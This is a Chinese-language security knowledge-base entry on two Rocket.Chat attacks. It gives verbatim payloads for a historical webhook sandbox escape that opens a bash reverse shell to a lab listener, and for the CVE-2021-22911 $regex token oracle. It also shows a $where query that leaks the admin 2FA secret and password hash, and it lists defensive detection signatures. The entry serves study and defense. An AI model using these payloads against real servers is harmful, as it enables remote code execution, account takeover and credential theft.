---
attack_surface: [配置缺陷, 注入类, 认证/授权绕过]
impact: [远程代码执行, 身份伪造, 信息泄露, 权限提升]
risk_level: 严重
prerequisites:
  - Rocket.Chat 与 Meteor/DDP 基础
  - MongoDB 查询与操作符基础
  - 管理员后台 Integrations 概念
related_techniques:
  - nosql-injection
  - account-takeover
  - sandbox-escape
difficulty: 中级
tools:
  - curl
  - Burp Suite
---

# Rocket.Chat — Webhook 沙箱逃逸与匿名 Meteor 方法 NoSQL 注入

> 关联文档：[NoSQL Injection](../../User%20input/Search/NoSQL%20Injection/README.md) · [Reset Forgotten Password Bypass](../../User%20input/Bypasses/Reset%20Forgotten%20Password%20Bypass/README.md) · [Account Takeover](../../User%20input/Bypasses/Account%20Takeover/README.md)

---

### 知识路径

```text
Rocket.Chat 安全（本文档）
  ├── 前置知识：Meteor 与 DDP — method 报文、params 数组
  ├── 前置知识：MongoDB 查询操作符 — $regex、$where
  ├── 技术一：Incoming WebHook 自定义脚本 → 沙箱逃逸 → RCE
  ├── 技术二：method.callAnon/<method> → NoSQL 运算符注入 → 重置令牌恢复
  └── 关联：NoSQL Injection — 通用操作符注入机制
```

---

# 0x01 原理与分类

## 1.0 TL;DR

Rocket.Chat 是一套基于 Meteor 框架、通过 REST 暴露服务端方法与可自定义 JavaScript 集成的团队协作平台，其历史版本在这两处分别留下了 Integration 脚本沙箱逃逸与 NoSQL 运算符注入的攻击面。攻击链一由管理员创建 Incoming WebHook，在自定义脚本中经 `console.log.constructor` 取回 Node.js `require`，再用 `child_process.exec` 反弹 shell；攻击链二由未认证攻击者向 `/api/v1/method.callAnon/<method>` 提交字符串化的 DDP 报文，以 `$regex` 前缀布尔 oracle 逐字符恢复 43 字符密码重置令牌，最后调用 `resetPassword` 接管**未启用 2FA** 的账户（启用 2FA 的目标还需先取得已认证会话并经 `$where` 泄露 2FA secret，见 4.1.2）。本文名词：**DDP** 是 Meteor 的客户端—服务端数据协议，`method` 报文携带方法名与 `params` 数组；**`method.callAnon`** 是 Rocket.Chat 把匿名 Meteor 方法映射到 REST 的端点；**布尔 oracle** 指服务端仅以“命中/未命中”的响应差异让攻击者逐位推断秘密值。

## 1.1 攻击面

| 攻击面 | 入口 | 权限要求 | 结果 |
|---|---|---|---|
| Integration 自定义脚本沙箱逃逸 | Administration > Integrations > Incoming，历史路径 `/admin/integrations/incoming` | 管理员 | 容器内命令执行、反向 shell |
| 匿名 Meteor 方法 NoSQL 运算符注入 | `POST /api/v1/method.callAnon/<method>` | 无（匿名） | 密码重置令牌恢复、账户接管 |
| `users.list` 过滤绕过 | 认证用户的查询参数 | 已认证用户 | 可经 `$where` 报错泄露任意用户字段（邮箱、口令哈希、2FA secret） |

## 1.2 分类依据

按“攻击者所需权限 + 信任边界”划分：Integration 脚本属于配置缺陷，攻击者先拿到管理员权限，再突破脚本沙箱这一层信任边界；该行为属于历史版本，当前官方文档称脚本运行于隔离 VM。`method.callAnon` 属于注入类与认证/授权绕过，入口对匿名开放，信任边界是方法是否把用户提供的对象当作 MongoDB 选择器而不是字符串。前者对应历史 RCE，后者对应 CVE-2021-22911（修复于 3.13.2、3.12.4、3.11.4）以及认证用户侧的 `$where` 过滤绕过。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

Rocket.Chat 把 Meteor 方法挂在 REST 下，端点形态为 `POST /api/v1/method.callAnon/<method>`；`getPasswordPolicy`、`sendForgotPasswordEmail`、`resetPassword` 均属于该方法族。向已知方法发送最小调用并观察响应是 `Meteor.Error` 还是正常结果，可确认匿名调用端点是否可达、目标版本是否仍暴露问题方法。

历史上 Incoming/Outgoing 集成配置位于 **Administration > Integrations**，Incoming 页面路径为 `/admin/integrations/incoming`；能访问该页面即说明当前会话具备集成管理权限。

版本判断两条线：Webhook 沙箱行为需结合部署配置实测，不能用版本号直接推断；NoSQL 注入的修复版本为 **3.13.2、3.12.4、3.11.4**，对应分支上低于修复版本的实例应优先排查。

## 2.2 前置条件与限制

**Integration 沙箱逃逸（历史）**

- 需要管理员权限，并能创建或编辑 Incoming WebHook；仅有管理员权限与创建集成的能力并不等于能执行主机命令。
- 目标须为沙箱可逃逸的历史部署；payload 在 HTB *Talkative* 环境演示，不能假定适用于当前 Rocket.Chat 发行版。
- 目标能向监听地址发起出站连接（反弹 shell 依赖该连通性）。
- `require`、`process.mainModule`、`child_process` 任一不可用即说明沙箱行为不同，该历史 payload 不适用；应先记录准确的 Rocket.Chat 版本与部署配置再下结论。

**匿名 Meteor 方法 NoSQL 注入**

- 可访问 `POST /api/v1/method.callAnon/<method>`，且目标保留有问题的匿名方法。
- 已知目标用户邮箱，且该用户**未启用 2FA**，并能为其触发密码重置流程；若目标启用了 2FA，仅恢复重置 token 不足以登录，需先取得已认证会话并经 `$where` 泄露 2FA secret（见 4.1.2）。
- 服务端处于修复前的版本（对应分支低于 3.13.2 / 3.12.4 / 3.11.4）。
- 认证用户侧的 `$where` 绕过需要有效会话。
- 公开利用按 **43 字符** token 逐位恢复；token 长度或字符集随实现变化时，该假定不成立。

---

# 0x03 Webhook 集成脚本沙箱逃逸

## 3.1 Historical Webhook Sandbox Escape

### 3.1.1 机制

Rocket.Chat 支持 Incoming 与 Outgoing 集成，并允许为集成编写自定义 JavaScript。当前官方文档称这些脚本在隔离 VM 中运行，因此管理员权限和创建集成的能力本身不意味着主机命令执行 <sup>[1]</sup>。

历史部署中，逃逸路径是从 `console` 的构造函数取回 Node.js `require`：`console.log.constructor` 即 `Function` 构造器，执行 `"return process.mainModule.require"` 返回 `require`，随后加载 `child_process` 执行系统命令。历史上 Incoming 与 Outgoing 集成都会暴露自定义脚本字段，下面的流程使用 Incoming WebHook。该 payload 在 Hack The Box *Talkative* 环境演示 <sup>[2]</sup>，不要假设它适用于当前 Rocket.Chat 发行版。

### 3.1.2 怎么用（payload 原样）

后台入口为 **Administration > Integrations > Incoming**，历史路径 `/admin/integrations/incoming`。

1. 打开 **Administration > Integrations**，创建一个 **Incoming WebHook**。
2. 配置一个已存在的目标频道，以及一个已存在的 **Post as** 用户。
3. 启用脚本，并在授权实验室中测试如下 payload：

```javascript
const require = console.log.constructor("return process.mainModule.require")()
const { exec } = require("child_process")
exec("bash -c 'bash -i >& /dev/tcp/10.10.14.4/9001 0>&1'")
```

4. 保存集成，复制生成的 Webhook URL。
5. 请求该 URL 触发 Incoming Webhook，并观察监听端是否收到连接。

示例中的 `10.10.14.4:9001` 为演示监听地址，测试时替换为实际控制的地址与端口。保存后生成的 Webhook URL 即调用入口。

### 3.1.3 条件与失败场景

- 当前版本按官方说明在隔离 VM 中运行集成脚本，不能仅凭管理员权限假定可逃逸到宿主机。
- `require`、`process.mainModule`、`child_process` 任一不可用，说明沙箱行为不同，该历史 payload 不适用；此时应记录准确的 Rocket.Chat 版本与部署配置，而不是仅凭版本号判定。
- 需要管理员能创建或编辑集成；低权限账户没有该入口。
- 反向 shell 依赖目标到监听地址的出站连通性，出站被过滤时不会回连。
- 该 payload 来自单个 HTB 环境，受影响版本区间未固定；不可外推到当前发行版。

---

# 0x04 匿名 Meteor 方法与 NoSQL 运算符注入

## 4.1 Anonymous Meteor methods and NoSQL operator injection

### 4.1.1 机制

通用操作符注入机制见 [NoSQL Injection](../../User%20input/Search/NoSQL%20Injection/README.md)。

Rocket.Chat 通过 REST 暴露 Meteor server methods，`POST /api/v1/method.callAnon/<method>` 无需认证即可执行方法。JSON 请求体的 `message` 字段存放字符串化的 DDP 报文，格式为 `{"msg":"method","method":"<method>","params":[...]}` <sup>[4]</sup>。公开利用通过该端点调用 `sendForgotPasswordEmail`、`getPasswordPolicy` 与 `resetPassword`。安全边界在于方法是否把未经校验的对象直接传入 MongoDB 选择器，而不是把它当作字符串处理 <sup>[3]</sup>。

`getPasswordPolicy(params)` 曾经执行 `Users.findOne({'services.password.reset.token': params.token})`，并且只在没有用户匹配时抛错。这构成布尔 oracle：先为已知地址触发重置邮件，再用 `$regex` 前缀逐字符恢复重置 token，最后调用 `resetPassword`。该问题为 **CVE-2021-22911**，修复于 **3.13.2、3.12.4、3.11.4** <sup>[3]</sup>。公开利用把不含 `Meteor.Error` 的响应当作匹配，按 **43 字符** 长度暴力恢复 token <sup>[4]</sup>。

认证用户侧，同一研究针对以字段名黑名单过滤的查询参数，用顶层 `$where` 绕过了 `users.list` 的过滤；`$where` 表达式内 `throw` 出的值会随 API 错误原样返回，可逐字段读出管理员的 email、口令哈希与 2FA secret<sup>[3]</sup>。

### 4.1.2 怎么用（payload 原样）

探测 token 前缀的请求如下：

```bash
curl -s -H 'Content-Type: application/json' https://chat.target/api/v1/method.callAnon/getPasswordPolicy \
  -d '{"message":"{\"msg\":\"method\",\"method\":\"getPasswordPolicy\",\"params\":[{\"token\":{\"$regex\":\"^A\"}}]}"}'
```

要点：

- `message` 是字符串化的 DDP 报文，内层 JSON 需要二次转义；服务端解出 `method` 与 `params` 后执行对应方法。
- `params[0].token` 传入的是对象 `{"$regex":"^A"}`，方法却把它当作 `services.password.reset.token` 的查询值，于是 MongoDB 按正则匹配 token 字段；`^A` 表示匹配以 `A` 开头的 token。
- 不含 `Meteor.Error` 的响应表示前缀命中；逐位追加字符并重复请求，即可恢复完整 token。

完整利用链：

1. 为目标邮箱调用 `sendForgotPasswordEmail`，触发重置邮件。
2. 反复调用 `getPasswordPolicy`，以 `$regex` 前缀做布尔判断，逐字符恢复 token。
3. 以恢复出的 token 调用 `resetPassword` 设置新密码，完成账户接管（参见 [Reset Forgotten Password Bypass](../../User%20input/Bypasses/Reset%20Forgotten%20Password%20Bypass/README.md) 与 [Account Takeover](../../User%20input/Bypasses/Account%20Takeover/README.md)）。

认证用户侧：`users.list` 的过滤黑名单只覆盖字段名，在查询参数中加入顶层 `$where` 即可绕过。示例（`<uid>`/`<token>` 为接管普通用户后得到的会话）：

```bash
curl -s -G 'https://chat.target/api/v1/users.list' \
  -H 'X-User-Id: <uid>' -H 'X-Auth-Token: <token>' \
  --data-urlencode 'query={"$where":"this.username===\"admin\" && (()=>{ throw this.services.totp.secret })()"}'
```

`$where` 在 MongoDB 内执行 JavaScript；表达式里 `throw` 出的值会随 API 错误原样返回，因此不仅能绕过字段名黑名单，还能逐字段读出管理员的 email、口令哈希与 2FA secret（[3] 的简化示例：`{"$where":"this.username==='admin' && (()=>{ throw this.secret })()"}`；[4] 使用 `this.services.totp.secret`）。

### 4.1.3 条件与失败场景

- 目标必须低于修复版本（3.13.2 / 3.12.4 / 3.11.4）；修复后的版本不再受此问题影响。
- 必须知道目标邮箱并能触发重置流程（`sendForgotPasswordEmail` 创建 token）；不要把“邮件送达”当作前置条件。
- 目标用户须未启用 2FA；否则即使恢复 token，`resetPassword` 仍需 2FA 验证（公开利用的 2FA 分支需先取得已认证会话，见 4.1.2）。
- 方法需把参数对象原样传给 MongoDB；若方法把 token 强制转成字符串或做类型校验，注入不成立。
- 响应必须可区分：若所有请求都返回相同错误或被统一拦截，布尔 oracle 失效。
- 公开利用假定 token 为 43 字符，字符集为大写字母、小写字母、数字、`-`、`_`（共 64 个候选）；目标 token 格式不同则长度或字符集假定失效，需按实际格式调整。
- `users.list` 的 `$where` 绕过需要已认证会话。

---

# 0x05 防御与工具

## 5.1 检测

- **集成审计**：监控 Incoming/Outgoing 集成的创建与脚本修改，关注脚本中出现 `console.log.constructor`、`process.mainModule`、`child_process`、`exec(` 等特征，以及非预期的管理员操作。
- **出站连接**：监控 Rocket.Chat 主机或容器向外部地址、非常用端口发起的出站连接，反向 shell 会在此暴露。
- **API 日志**：检索 `POST /api/v1/method.callAnon/` 请求中 `message` 字段含 `$regex`、`$ne` 等操作符的调用；同时检索 `GET /api/v1/users.list` 的 `query` 参数含顶层 `$where` 的请求（`$where` 不走 `method.callAnon`）。对 `sendForgotPasswordEmail` 之后同一来源高频调用 `getPasswordPolicy`、且 `token.$regex` 前缀逐字符递增的模式，按 token 爆破告警。
- **版本盘点**：排查对应分支低于 3.13.2 / 3.12.4 / 3.11.4 的实例。

## 5.2 加固

- 升级到包含修复的 3.13.2、3.12.4 或 3.11.4 及更高版本；集成脚本沙箱问题以当前官方文档描述的隔离 VM 行为为准，保持版本更新。
- 最小化管理员与集成创建权限，定期审计现有集成脚本。
- 对 Rocket.Chat 主机与容器实施出站过滤，限制其主动外连。
- 服务端对方法参数做类型校验与白名单：token 等字段只接受字符串，拒绝以 `$` 开头的对象键；不要依赖字段名黑名单，顶层 `$where` 等操作符同样需要拦截。
- 评估匿名方法的暴露面，关闭业务不需要的 `method.callAnon` 调用路径。

## 5.3 工具

- `curl`：构造 `method.callAnon` 请求，payload 见 4.1.2。
- CVE-2021-22911 公开利用脚本（CsEnox）— 见参考资料 [4]
- Burp Suite 等拦截代理：改写 `message` 字段、自动化逐字符 oracle 与重放。

## 参考资料

- [1] [Rocket.Chat documentation - Integrations](https://docs.rocket.chat/docs/integrations)
- [2] [0xdf - HTB: Talkative, Rocket.Chat webhook execution](https://0xdf.gitlab.io/2022/08/27/htb-talkative.html#shell-as-root-in-rocket-chat-container)
- [3] [SonarSource - NoSQL Injections in Rocket.Chat 3.12.1](https://www.sonarsource.com/blog/nosql-injections-in-rocket-chat/)
- [4] [CsEnox - CVE-2021-22911 exploit](https://github.com/CsEnox/CVE-2021-22911/blob/main/exploit.py)